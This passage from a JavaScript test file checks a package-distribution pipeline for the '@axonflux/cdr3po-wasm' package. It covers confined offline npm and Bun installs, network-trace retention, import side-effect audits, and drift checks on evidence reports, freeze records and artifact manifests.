            readablePaths: confined.readablePaths,
            writablePaths: confined.writablePaths,
          });
          assert.ok(audit.executedArgv.some((argv) => argv[0].startsWith('/run/cdr3po-pinned/')));
        } finally {
          removeNetworkTraceFiles(tracePrefix);
        }
      } finally {
        for (const descriptor of opened) fs.closeSync(descriptor);
      }
    }
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('network confinement runs package-manager-generated locked npm and Bun installs without exposing the repository', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-install-'));
  const packageRoot = path.join(root, 'archive', 'package');
  const candidatePath = path.join(root, 'candidate.tgz');
  const environmentAlias = path.resolve('.pixi/envs/default');
  const environmentRoot = fs.realpathSync.native(environmentAlias);
  const executables = {
    bun: path.join(environmentAlias, 'bin/bun'),
    node: path.join(environmentAlias, 'bin/node'),
    npmCli: path.join(environmentAlias, 'lib/node_modules/npm/bin/npm-cli.js'),
  };
  try {
    fs.mkdirSync(packageRoot, { recursive: true });
    const packageJson = {
      engines: { bun: '>=1.4', node: '>=22' },
      exports: { '.': './index.js' },
      license: 'MIT',
      name: '@axonflux/cdr3po-wasm',
      type: 'module',
      version: '1.4.0',
    };
    fs.writeFileSync(path.join(packageRoot, 'package.json'), canonicalJson(packageJson));
    fs.writeFileSync(path.join(packageRoot, 'index.js'), 'export const confinedInstallProbe = true;\n');
    writeTarGzip(candidatePath, packageRoot, ['index.js', 'package.json']);
    const candidateBytes = fs.readFileSync(candidatePath);
    const binding = {
      candidate: {
        integrity: `sha512-${crypto.createHash('sha512').update(candidateBytes).digest('base64')}`,
        package: packageJson.name,
        path: candidatePath,
        version: packageJson.version,
      },
      packageJson,
    };

    for (const runtime of ['npm', 'bun']) {
      const work = path.join(root, runtime);
      fs.mkdirSync(work);
      fs.writeFileSync(
        path.join(work, 'package.json'),
        canonicalJson({
          dependencies: { [packageJson.name]: `file:${candidatePath}` },
          name: `cdr3po-${runtime}-confinement-probe`,
          private: true,
          version: '1.4.0',
        }),
      );
      const lockBootstrapCommand = runtime === 'npm' ? executables.node : executables.bun;
      const lockBootstrapArgs = runtime === 'npm'
        ? [
            executables.npmCli,
            'install',
            '--package-lock-only',
            '--ignore-scripts',
            '--no-audit',
            '--no-fund',
            '--offline',
          ]
        : ['install', '--lockfile-only', '--ignore-scripts', '--offline', '--save-text-lockfile'];
      const lockBootstrap = spawnSync(lockBootstrapCommand, lockBootstrapArgs, {
        cwd: work,
        encoding: 'utf8',
        env: { LC_ALL: 'C', TZ: 'UTC' },
      });
      assert.equal(lockBootstrap.status, 0, `${runtime} lock bootstrap: ${lockBootstrap.stderr}`);
      const lockPath = path.join(work, runtime === 'npm' ? 'package-lock.json' : 'bun.lock');
      const lock = runtime === 'npm'
        ? JSON.parse(fs.readFileSync(lockPath, 'utf8'))
        : parseBunConsumerLock(fs.readFileSync(lockPath));
      if (runtime === 'npm') verifyNpmConsumerLock(lock, binding, work);
      else verifyBunConsumerLock(lock, binding, work);
      fs.rmSync(path.join(work, 'node_modules'), { force: true, recursive: true });
      const tracePrefix = createNetworkTracePrefix(root);
      try {
        const command = runtime === 'npm' ? executables.node : executables.bun;
        const args = runtime === 'npm'
          ? [executables.npmCli, 'ci', '--ignore-scripts', '--no-audit', '--no-fund', '--offline']
          : ['install', '--frozen-lockfile', '--ignore-scripts', '--offline'];
        const commandPath = fs.realpathSync.native(command);
        const commandDescriptor = fs.openSync(commandPath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
        const opened = [commandDescriptor];
        try {
          const pinnedFiles = [{
            descriptor: commandDescriptor,
            environmentRoot,
            kind: runtime === 'npm' ? 'node' : 'bun',
            path: commandPath,
            sourcePaths: [command],
          }];
          if (runtime === 'npm') {
            const npmPath = fs.realpathSync.native(executables.npmCli);
            const npmDescriptor = fs.openSync(npmPath, fs.constants.O_RDONLY | fs.constants.O_NOFOLLOW);
            opened.push(npmDescriptor);
            pinnedFiles.push({
              descriptor: npmDescriptor,
              environmentRoot,
              kind: 'npm',
              path: npmPath,
              sourcePaths: [executables.npmCli],
            });
          }
          const privateRuntime = preparePinnedRuntime(pinnedFiles, command, args);
          const { confined: confinement, result } = runNetworkConfinement(
            privateRuntime.command,
            privateRuntime.args,
            {
              cwd: work,
              env: privateRuntime.environment,
              maxBuffer: 16 * 1024 * 1024,
              timeout: 30_000,
              inheritedFileDescriptors: privateRuntime.descriptors,
              tracePrefix,
              readablePaths: [candidatePath],
              writablePaths: [work],
              inheritedFileBinds: privateRuntime.binds,
              pinnedRuntimeMounts: privateRuntime.mounts,
              environment: privateRuntime.runtimeEnvironment,
            },
          );
          assert.equal(result.status, 0, `${runtime}: ${Buffer.from(result.stderr ?? []).toString('utf8')}`);
          assert.equal(
            fs.existsSync(path.join(work, 'node_modules/@axonflux/cdr3po-wasm/package.json')),
            true,
            `${runtime} did not install the package`,
          );
          const audit = auditNetworkTrace(tracePrefix, {
            bubblewrapExec: confinement.bubblewrapExec,
            readablePaths: confinement.readablePaths,
            writablePaths: confinement.writablePaths,
          });
          assert.equal(audit.status, 'passed');
          assert.deepEqual(audit.filesystem.readablePaths, [candidatePath]);
          assert.deepEqual(audit.filesystem.writablePaths, [work]);
          assert.equal(
            audit.filesystem.readablePaths.some((candidate) => candidate === environmentAlias),
            false,
          );
          assert.equal(
            audit.filesystem.readablePaths.some((candidate) => candidate === environmentRoot),
            false,
          );
        } finally {
          for (const descriptor of opened) fs.closeSync(descriptor);
        }
      } finally {
        removeNetworkTraceFiles(tracePrefix);
      }
    }
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('network traces can be retained under controlled staging before raw cleanup', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-retain-'));
  const tracePrefix = createNetworkTracePrefix(root);
  const traceFile = `${tracePrefix}.101`;
  try {
    fs.writeFileSync(traceFile, 'execve("/bin/true", ["/bin/true"], 0x0) = 0\n');
    const retained = retainNetworkTraceFiles(tracePrefix, path.join(root, 'retained'));
    assert.equal(retained.files.length, 1);
    assert.deepEqual(measurement(retained.files[0].path), {
      bytes: retained.files[0].bytes,
      sha256: retained.files[0].sha256,
    });
    removeNetworkTraceFiles(tracePrefix);
    assert.equal(fs.existsSync(traceFile), false);
    assert.equal(fs.existsSync(retained.files[0].path), true);
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('retained trace physical paths can be promoted to final evidence identities', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-promote-'));
  const stagingRoot = path.join(root, '.evidence.staging');
  const evidenceRoot = path.join(root, 'evidence');
  const tracePrefix = createNetworkTracePrefix(stagingRoot);
  const traceFile = `${tracePrefix}.101`;
  try {
    fs.writeFileSync(traceFile, 'execve("/bin/true", ["/bin/true"], 0x0) = 0\n');
    const retained = retainNetworkTraceFiles(
      tracePrefix,
      path.join(stagingRoot, 'consumers/network-traces/runtime'),
    );
    assert.ok(retained.files[0].path.startsWith(`${stagingRoot}${path.sep}`));
    assert.ok(retained.files[0].physicalPath.startsWith(`${stagingRoot}${path.sep}`));
    fs.renameSync(stagingRoot, evidenceRoot);
    const finalPath = path.join(
      evidenceRoot,
      path.relative(stagingRoot, retained.files[0].path),
    );
    assert.deepEqual(measurement(finalPath), {
      bytes: retained.files[0].bytes,
      sha256: retained.files[0].sha256,
    });
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('retained trace identities can target final evidence paths before promotion', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-network-portable-'));
  const stagingRoot = path.join(root, '.evidence.staging');
  const evidenceRoot = path.join(root, 'evidence');
  const tracePrefix = createNetworkTracePrefix(stagingRoot);
  const traceFile = `${tracePrefix}.101`;
  try {
    fs.writeFileSync(traceFile, 'execve("/bin/true", ["/bin/true"], 0x0) = 0\n');
    const physicalRoot = path.join(stagingRoot, 'consumers/network-traces/runtime');
    const recordedRoot = path.join(evidenceRoot, 'consumers/network-traces/runtime');
    const retained = retainNetworkTraceFiles(tracePrefix, physicalRoot, undefined, recordedRoot);
    assert.equal(retained.root, recordedRoot);
    assert.ok(retained.files[0].path.startsWith(`${evidenceRoot}${path.sep}`));
    assert.equal(fs.existsSync(retained.files[0].path), false);
    assert.equal(fs.existsSync(retained.files[0].physicalPath), true);
    const { path: recordedPath, bytes, sha256 } = retained.files[0];
    const report = { commandResults: [{ label: 'browser install', networkConfinement: {
      retainedTraces: { ...retained, files: [{ path: recordedPath, bytes, sha256 }] },
    } }] };
    assertBrowserTraceRetention(report, stagingRoot, evidenceRoot);
    const staged = retained.files[0].physicalPath;
    const original = fs.readFileSync(staged);
    fs.writeFileSync(staged, Buffer.alloc(original.length));
    assert.throws(() => assertBrowserTraceRetention(report, stagingRoot, evidenceRoot), /retained trace identity drift/);
    fs.writeFileSync(staged, original);
    fs.renameSync(stagingRoot, evidenceRoot);
    assert.deepEqual(measurement(retained.files[0].path), {
      bytes: retained.files[0].bytes,
      sha256: retained.files[0].sha256,
    });
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('root import permission audit rejects reference reads outside the installed package', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-root-import-'));
  try {
    const installedRoot = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    const referencePath = path.join(root, 'controlled-reference.fa');
    fs.mkdirSync(path.join(installedRoot, 'npm/dist'), { recursive: true });
    fs.writeFileSync(referencePath, '>controlled\nACGT\n');
    fs.writeFileSync(
      path.join(installedRoot, 'npm/dist/index.js'),
      [
        'import fs from "node:fs";',
        `fs.readFileSync(${JSON.stringify(referencePath)});`,
        'export const PACKAGE_NAME = "@axonflux/cdr3po-wasm";',
        'export const VERSION = "1.4.0";',
        `export const PACKAGE_METADATA = Object.freeze({ publicationStatus: "${PUBLICATION_STATUS}" });`,
        'export const COMPATIBILITY_PROFILES = Object.freeze([Object.freeze({ queryPreparationPolicy: "iupac-query-preparation/1", runtimeLimitPolicy: "runtime-limits/2" })]);',
        '',
      ].join('\n'),
    );
    const binding = {
      candidate: { package: '@axonflux/cdr3po-wasm', version: '1.4.0' },
      inventory: { paths: ['npm/dist/index.js', 'package.json'] },
      policy: {
        publicationStatus: PUBLICATION_STATUS,
        queryPreparationPolicy: QUERY_PREPARATION_POLICY,
        runtimeLimitPolicy: RUNTIME_LIMIT_POLICY,
      },
    };
    const commands = [];
    await assert.rejects(
      verifyRootImportSideEffects(
        installedRoot,
        binding,
        markedProcessStub(),
        monotonicNow(),
        commands,
      ),
      /root import side-effect audit exited 1/,
    );
    assert.equal(commands.length, 0);
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('root import permission audit rejects packaged reference reads', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-root-import-packaged-'));
  try {
    const installedRoot = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    fs.mkdirSync(path.join(installedRoot, 'npm/dist'), { recursive: true });
    fs.mkdirSync(path.join(installedRoot, 'references'), { recursive: true });
    fs.writeFileSync(path.join(installedRoot, 'references/human-bcr@1.fa.gz'), 'controlled-reference');
    fs.writeFileSync(path.join(installedRoot, 'package.json'), canonicalJson({ type: 'module' }));
    fs.writeFileSync(
      path.join(installedRoot, 'npm/dist/index.js'),
      [
        'import fs from "node:fs";',
        'import { fileURLToPath } from "node:url";',
        'fs.readFileSync(fileURLToPath(new URL("../../references/human-bcr@1.fa.gz", import.meta.url)));',
        'export const PACKAGE_NAME = "@axonflux/cdr3po-wasm";',
        'export const VERSION = "1.4.0";',
        `export const PACKAGE_METADATA = Object.freeze({ publicationStatus: "${PUBLICATION_STATUS}" });`,
        'export const COMPATIBILITY_PROFILES = Object.freeze([Object.freeze({ queryPreparationPolicy: "iupac-query-preparation/1", runtimeLimitPolicy: "runtime-limits/2" })]);',
        '',
      ].join('\n'),
    );
    const binding = {
      candidate: { package: '@axonflux/cdr3po-wasm', version: '1.4.0' },
      inventory: {
        paths: [
          'npm/dist/index.js',
          'package.json',
          'references/human-bcr@1.fa.gz',
        ],
      },
      policy: {
        publicationStatus: PUBLICATION_STATUS,
        queryPreparationPolicy: QUERY_PREPARATION_POLICY,
        runtimeLimitPolicy: RUNTIME_LIMIT_POLICY,
      },
    };
    await assert.rejects(
      verifyRootImportSideEffects(
        installedRoot,
        binding,
        markedProcessStub(),
        monotonicNow(),
        [],
      ),
      /root import side-effect audit exited 1/,
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('Bun root import audit uses Bun with auto-install disabled', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-root-import-bun-'));
  try {
    const installedRoot = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    fs.mkdirSync(path.join(installedRoot, 'npm/dist'), { recursive: true });
    fs.writeFileSync(path.join(installedRoot, 'package.json'), canonicalJson({ type: 'module' }));
    fs.writeFileSync(
      path.join(installedRoot, 'npm/dist/index.js'),
      [
        'export const PACKAGE_NAME = "@axonflux/cdr3po-wasm";',
        'export const VERSION = "1.4.0";',
        `export const PACKAGE_METADATA = Object.freeze({ publicationStatus: "${PUBLICATION_STATUS}" });`,
        'export const COMPATIBILITY_PROFILES = Object.freeze([Object.freeze({ queryPreparationPolicy: "iupac-query-preparation/1", runtimeLimitPolicy: "runtime-limits/2" })]);',
        '',
      ].join('\n'),
    );
    const binding = {
      candidate: { package: '@axonflux/cdr3po-wasm', version: '1.4.0' },
      inventory: { paths: ['npm/dist/index.js', 'package.json'] },
      policy: {
        publicationStatus: PUBLICATION_STATUS,
        queryPreparationPolicy: QUERY_PREPARATION_POLICY,
        runtimeLimitPolicy: RUNTIME_LIMIT_POLICY,
      },
    };
    const commands = [];
    const evidence = await verifyRootImportSideEffects(
      installedRoot,
      binding,
      markedProcessStub(),
      monotonicNow(),
      commands,
      root,
      root,
      'bun',
    );
    assert.equal(evidence.mode, 'bun-no-install-confinement-subprocess');
    assert.equal(commands.length, 1);
    assert.equal(commands[0].argv[0], path.resolve('.pixi/envs/default/bin/bun'));
    assert.equal(commands[0].argv[1], '--no-install');
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('Bun root import audit rejects trace-observed packaged reference reads', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-root-import-bun-reference-'));
  try {
    const installedRoot = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    fs.mkdirSync(path.join(installedRoot, 'npm/dist'), { recursive: true });
    fs.mkdirSync(path.join(installedRoot, 'references'), { recursive: true });
    fs.writeFileSync(path.join(installedRoot, 'package.json'), canonicalJson({ type: 'module' }));
    fs.writeFileSync(path.join(installedRoot, 'references/human-bcr@1.fa.gz'), 'controlled-reference');
    fs.writeFileSync(
      path.join(installedRoot, 'npm/dist/index.js'),
      [
        'export const PACKAGE_NAME = "@axonflux/cdr3po-wasm";',
        'export const VERSION = "1.4.0";',
        `export const PACKAGE_METADATA = Object.freeze({ publicationStatus: "${PUBLICATION_STATUS}" });`,
        'export const COMPATIBILITY_PROFILES = Object.freeze([Object.freeze({ queryPreparationPolicy: "iupac-query-preparation/1", runtimeLimitPolicy: "runtime-limits/2" })]);',
        '',
      ].join('\n'),
    );
    const binding = {
      candidate: { package: '@axonflux/cdr3po-wasm', version: '1.4.0' },
      inventory: {
        paths: ['npm/dist/index.js', 'package.json', 'references/human-bcr@1.fa.gz'],
      },
      policy: {
        publicationStatus: PUBLICATION_STATUS,
        queryPreparationPolicy: QUERY_PREPARATION_POLICY,
        runtimeLimitPolicy: RUNTIME_LIMIT_POLICY,
      },
    };
    const runProcess = markInjectedTestRunner((command, args, options) => ({
      ...spawnProcess(command, args, options),
      networkConfinement: {
        schema: 'cdr3po.runtime-network-confinement/1',
        status: 'passed',
        mode: 'injected-test-process-runner',
        filesystem: {
          schema: 'cdr3po.filesystem-confinement/1',
          readablePaths: [],
          writablePaths: [],
          privateRuntimePaths: [],
        },
        monitoredFileReads: {
          schema: 'cdr3po.monitored-file-reads/1',
          total: 1,
          files: [{ id: 'references/human-bcr@1.fa.gz', reads: 1 }],
        },
        namespace: { externalInterfaces: false, loopbackOnly: true },
        traceFiles: [],
        descendantProcessTraceCount: 0,
        nonemptyDescendantTraceCount: 0,
        processSyscallCount: 0,
        runtimeExecCount: 0,
        runtimeTraceCount: 0,
        runtimeProcessSyscallCount: 0,
        syscallCount: 0,
        internetSocketCount: 0,
        families: [],
        executedArgv: [],
        violations: [],
      },
    }));
    await assert.rejects(
      verifyRootImportSideEffects(
        installedRoot,
        binding,
        runProcess,
        monotonicNow(),
        [],
        root,
        root,
        'bun',
      ),
      /root import read packaged reference files/,
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('distribution report, summary, evidence inventory, and freeze contracts reject policy drift', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    const storageRoot = fixture.root;
    const workspace = identifyWorkspace(storageRoot);
    const cargoManifestPath = path.join(fixture.root, 'Cargo.toml');
    fs.writeFileSync(cargoManifestPath, '[package]\nname = "cdr3po"\nversion = "1.4.0"\n');
    const metadataAndRightsAudit = auditMetadataAndRights(binding, cargoManifestPath);
    const evidenceRoot = path.join(storageRoot, 'evidence');
    fs.mkdirSync(evidenceRoot);
    fs.writeFileSync(path.join(evidenceRoot, 'support.json'), canonicalJson({ status: 'passed' }));
    const inventory = buildEvidenceInventory(evidenceRoot, { recordedRoot: evidenceRoot });
    const storedCandidate = {
      path: path.join(storageRoot, 'candidate', binding.candidate.sha256, binding.candidate.filename),
      filename: binding.candidate.filename,
      bytes: binding.candidate.bytes,
      sha256: binding.candidate.sha256,
      sha512: binding.candidate.sha512,
      integrity: binding.candidate.integrity,
    };
    const freezeRecordPath = path.join(evidenceRoot, 'freeze-record.json');
    const postFreezeAttestationPath = path.join(evidenceRoot, 'post-freeze-attestation.json');
    fs.writeFileSync(freezeRecordPath, '{}\n');
    fs.writeFileSync(postFreezeAttestationPath, '{}\n');
    const report = buildDistributionReport({
      binding,
      bindingRecord: { path: path.join(storageRoot, 'candidate-binding.json'), bytes: 1, sha256: '1'.repeat(64) },
      storageControl: workspace,
      storageFreeze: storageFreezePlan({
        binding,
        evidenceInventory: inventory,
        storedCandidate,
        freezeRecord: { path: freezeRecordPath, ...measurement(freezeRecordPath) },
        postFreezeAttestation: {
          path: postFreezeAttestationPath,
          ...measurement(postFreezeAttestationPath),
        },
      }),
      commands: [distributionCommandResultFixture(storageRoot)],
      commandReadAudit: distributionCommandReadAuditFixture(),
      consumers: { npm: consumerReportFixture(), bun: consumerReportFixture() },
      browser: {
        status: 'passed',
        npmCacheSeed: browserNpmCacheSeedFixture(),
        installInputs: {
          before: {
            packageJson: { bytes: 1, sha256: 'c'.repeat(64) },
            packageLock: { bytes: 1, sha256: 'd'.repeat(64) },
          },
          after: {
            packageJson: { bytes: 1, sha256: 'c'.repeat(64) },
            packageLock: { bytes: 1, sha256: 'd'.repeat(64) },
          },
        },
        liveInputs: {
          fixture: { bytes: 1, sha256: '6'.repeat(64) },
          queries: {
            'human-igh.fa': { bytes: 1, sha256: '7'.repeat(64) },
            'mouse-igh.fa': { bytes: 1, sha256: '8'.repeat(64) },
          },
          tooling: {
            'browser_example_playwright.py': { bytes: 1, sha256: '9'.repeat(64) },
            'browser_example_smoke.mjs': { bytes: 1, sha256: 'a'.repeat(64) },
            'serve-browser-example.mjs': { bytes: 1, sha256: 'b'.repeat(64) },
          },
        },
      },
      inventory: { status: 'passed' },
      leakAudit: { status: 'passed' },
      metadataAndRightsAudit,
      noUploadAudit: { status: 'passed' },
      generatedEvidenceLeakAudit: { status: 'passed' },
      toolchains: distributionToolchainFixture(),
      checks: distributionPhaseChecks(binding),
      startedAt: '2026-11-28T12:00:00.000Z',
      checksCompletedAt: '2026-11-28T12:01:00.000Z',
    });
    validateDistributionReport(report);
    assert.equal(report.status, 'DISTRIBUTION_CHECKS_PASSED_FREEZE_PENDING');
    for (const runtime of ['npm', 'bun']) {
      for (const mutate of [
        (profile) => { profile.qualification = { status: 'unqualified', evidenceId: null, reason: 'PROFILE_NOT_QUALIFIED' }; },
        (profile) => { profile.revision = 4; },
        (profile) => { profile.organism = 'human'; },
        (profile) => { profile.locus = 'IGH'; },
        (profile) => { profile.scopeFailures = {}; },
      ]) {
        const drift = structuredClone(report);
        mutate(drift.consumers[runtime].behavior.exactProfiles[0]);
        assert.throws(() => validateDistributionReport(drift), /profile provenance drift/);
      }
    }
    const cliCandidate = structuredClone(report);
    cliCandidate.candidate.package = '@axonflux/cdr3po';
    assert.throws(() => validateDistributionReport(cliCandidate), /distribution candidate package drift/);
    const cliTarball = structuredClone(report);
    cliTarball.candidate.filename = 'axonflux-cdr3po-1.4.0.tgz';
    assert.throws(() => validateDistributionReport(cliTarball), /distribution candidate filename drift/);
    assert.deepEqual(report.workspace, workspace);
    assert.deepEqual(report.storageFreeze.workspace, workspace);
    const staleWorkspace = structuredClone(report);
    staleWorkspace.workspace.rootIdentity.inode = String(BigInt(workspace.rootIdentity.inode) + 1n);
    assert.throws(() => validateDistributionReport(staleWorkspace), /workspace.*identity changed/);
    const successfulUnixCommunication = structuredClone(report);
    successfulUnixCommunication.commands[0].networkConfinement.violations = [
      { file: 'trace.1', rule: 'af-unix-forbidden' },
    ];
    assert.throws(
      () => validateDistributionReport(successfulUnixCommunication),
      /distribution invalidation commands binding drift/,
    );
    const missingGateSource = structuredClone(report);
    missingGateSource.invalidation.nodes.gates.files = null;
    assert.throws(
      () => validateDistributionReport(missingGateSource),
      /distribution invalidation gate-source identities are missing/,
    );
    const missingEndpoint = structuredClone(report);
    delete missingEndpoint.invalidation.nodes.freeze;
    assert.throws(
      () => validateDistributionReport(missingEndpoint),
      /distribution invalidation node is missing: freeze/,
    );
    const cyclic = structuredClone(report);
    cyclic.invalidation.edges.push(['completedEvidence', 'sourceAndLineage']);
    assert.throws(
      () => validateDistributionReport(cyclic),
      /distribution invalidation graph contains a cycle/,
    );
    const driftedBrowserLock = structuredClone(report);
    driftedBrowserLock.browser.installInputs.after.packageLock.sha256 = 'e'.repeat(64);
    assert.throws(
      () => validateDistributionReport(driftedBrowserLock),
      /distribution invalidation browser binding drift/,
    );
    const summary = distributionSummary(report);
    validateDistributionSummary(report, summary);
    assert.match(summary, /controlled evidence freeze: \*\*pending terminal verification\*\*/u);
    assert.match(summary, /Only the verified `terminal-evidence-envelope\.json` attests completed Distribution Qualification/u);
    assert.throws(
      () => validateDistributionSummary(report, summary.replace('**pending terminal verification**', '**passed**')),
      /distribution summary is missing.*pending terminal verification/u,
    );
    assert.throws(
      () => validateDistributionSummary(report, summary.replace('External distribution of the unqualified tarball remains prohibited.', '')),
      /distribution summary is missing External distribution of the unqualified tarball remains prohibited/,
    );

    fs.writeFileSync(path.join(evidenceRoot, 'report.json'), canonicalJson(report));
    const recordedEvidenceRoot = path.join(storageRoot, 'final-evidence');
    const freezeInventory = buildEvidenceInventory(evidenceRoot, {
      recordedRoot: recordedEvidenceRoot,
    });
    validateEvidenceInventory(freezeInventory, recordedEvidenceRoot);
    const freeze = buildFreezeRecord({
      binding,
      evidenceInventory: freezeInventory,
      storageControl: workspace,
      storedCandidate: {
        path: path.join(storageRoot, 'candidate', binding.candidate.sha256, binding.candidate.filename),
        filename: binding.candidate.filename,
        bytes: binding.candidate.bytes,
        sha256: binding.candidate.sha256,
        sha512: binding.candidate.sha512,
        integrity: binding.candidate.integrity,
      },
      postFreeze: {
        candidateSha256: binding.candidate.sha256,
        evidenceInventoryAggregateSha256: freezeInventory.aggregateSha256,
      },
      finalBindingAttestation: {
        phase: 'freeze-record-before',
        status: 'passed',
        candidateSha256: binding.candidate.sha256,
      },
      finalReportAttestation: {
        phase: 'report-finalization-before',
        status: 'passed',
        candidateSha256: binding.candidate.sha256,
      },
      reattestations: {
        path: path.join(recordedEvidenceRoot, 'candidate-reattestations.json'),
        bytes: 1,
        sha256: '3'.repeat(64),
      },
      preFreezeChecks: {
        path: path.join(freezeInventory.root, 'pre-freeze-checks.json'),
        bytes: 2,
        sha256: '4'.repeat(64),
      },
      toolchains: distributionToolchainFixture(),
      frozenAt: '2026-11-28T12:02:00.000Z',
    });
    validateFreezeRecord(freeze, binding);
    assert.deepEqual(freeze.workspace, workspace);
    assert.equal(freeze.distributionQualification.preFreezeChecks.sha256, '4'.repeat(64));
    const postFreeze = buildPostFreezeAttestation({
      binding,
      freezeRecordIdentity: {
        path: path.join(recordedEvidenceRoot, 'freeze-record.json'),
        bytes: 1,
        sha256: '6'.repeat(64),
      },
      evidenceInventory: freezeInventory,
      storedCandidate: freeze.candidate.stored,
      attestedAt: '2026-11-28T12:03:00.000Z',
      bindingAttestation: {
        phase: 'post-freeze-before-report',
        status: 'passed',
        candidateSha256: binding.candidate.sha256,
      },
      preFreezeChecks: freeze.distributionQualification.preFreezeChecks,
    });
    validatePostFreezeAttestation(postFreeze, binding);
    assert.deepEqual(postFreeze.distributionQualification, freeze.distributionQualification);
    const drifted = structuredClone(freeze);
    drifted.authorization.publicationAuthorized = true;
    assert.throws(() => validateFreezeRecord(drifted, binding));
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('final artifact manifest rejects missing, duplicated, and stale artifact identities', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-final-manifest-'));
  try {
    const paths = {
      binding: 'candidate-binding.json',
      evidenceInventory: 'evidence-inventory.json',
      finalGeneratedEvidenceLeakAudit: 'audits/generated-evidence-leak-audit-final.json',
      freezeRecord: 'freeze-record.json',
      postFreezeAttestation: 'post-freeze-attestation.json',
      reattestations: 'candidate-reattestations.json',
      report: 'distribution-qualification-report.json',
      summary: 'SUMMARY.md',
    };
    const artifacts = {};
    for (const [name, relative] of Object.entries(paths)) {
      const file = path.join(root, relative);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, `${name}\n`);
      artifacts[name] = { path: file, ...measurement(file) };
    }
    const manifest = buildFinalArtifactManifest({
      root,
      artifacts,
      candidateSha256: '8'.repeat(64),
      createdAt: '2026-11-28T12:00:00.000Z',
    });
    validateFinalArtifactManifest(manifest, root);

    const missing = structuredClone(manifest);
    delete missing.artifacts.summary;
    assert.throws(() => validateFinalArtifactManifest(missing, root), /final artifact manifest set drift/);

    const duplicated = structuredClone(manifest);
    duplicated.artifacts.summary.path = duplicated.artifacts.report.path;
    assert.throws(() => validateFinalArtifactManifest(duplicated, root), /manifest path is duplicated/);

    const extraTopLevel = structuredClone(manifest);
    extraTopLevel.controlledPayload = 'forbidden';
    assert.throws(() => validateFinalArtifactManifest(extraTopLevel, root), /final artifact manifest keys drift/);

    const extraArtifactField = structuredClone(manifest);
    extraArtifactField.artifacts.summary.controlledPayload = 'forbidden';
    assert.throws(
      () => validateFinalArtifactManifest(extraArtifactField, root),
      /summary manifest identity keys drift/,
    );

    fs.appendFileSync(manifest.artifacts.report.path, 'drift\n');
    assert.notDeepEqual(measurement(manifest.artifacts.report.path), {
      bytes: manifest.artifacts.report.bytes,
      sha256: manifest.artifacts.report.sha256,
    });
    assert.throws(
      () => buildFinalArtifactManifest({
        root,
        artifacts: manifest.artifacts,
        candidateSha256: manifest.candidateSha256,
        createdAt: manifest.createdAt,
      }),
      /final artifact manifest identity drift: report/,
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('completed evidence identity binds the frozen terminal artifact set', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-completed-evidence-'));
  try {
    const paths = {
      binding: 'candidate-binding.json',
      evidenceInventory: 'evidence-inventory.json',
      finalArtifactManifest: 'final-artifact-manifest.json',
      finalGeneratedEvidenceLeakAudit: 'audits/generated-evidence-leak-audit-final.json',
      finalManifestLeakAudit: 'audits/generated-evidence-leak-audit-manifest.json',
      freezeRecord: 'freeze-record.json',
      postFreezeAttestation: 'post-freeze-attestation.json',
      reattestations: 'candidate-reattestations.json',
      report: 'distribution-qualification-report.json',
      summary: 'SUMMARY.md',
    };
    const artifacts = {};
    for (const [name, relative] of Object.entries(paths)) {
      const file = path.join(root, relative);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, `${name}\n`);
      artifacts[name] = { path: file, ...measurement(file) };
    }
    assert.throws(
      () => buildCompletedEvidenceIdentity({
        root,
        candidateSha256: '9'.repeat(64),
        createdAt: '2026-12-01T12:00:00.000Z',
        artifacts,
      }),
      /must be immutable \(0444\)/,
    );
    makeImmutableTree(root);
    const identity = buildCompletedEvidenceIdentity({
      root,
      candidateSha256: '9'.repeat(64),
      createdAt: '2026-12-01T12:00:00.000Z',
      artifacts,
    });
    validateCompletedEvidenceIdentity(identity, root);
    assert.equal(identity.status, 'DISTRIBUTION_COMPLETION_CORE_READY_TERMINAL_ENVELOPE_PENDING');
    makeTestTreeWritable(root);
    fs.appendFileSync(artifacts.report.path, 'drift\n');
    makeImmutableTree(root);
    assert.throws(
      () => validateCompletedEvidenceIdentity(identity, root),
      /completed evidence artifact identity drift: report/,
    );
  } finally {
    removeFinalCandidateFixture(root);
  }
});

test('terminal evidence envelope binds completion, freeze, leak audits, and checksum sidecars', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-terminal-evidence-'));
  try {
    const candidateSha256 = 'a'.repeat(64);
    const createdAt = '2026-12-01T12:00:00.000Z';
    const sidecarTargets = [
      'candidate-binding.json',
      'candidate-reattestations.json',
      'completed-evidence.json',
      'distribution-qualification-report.json',
      'evidence-inventory.json',
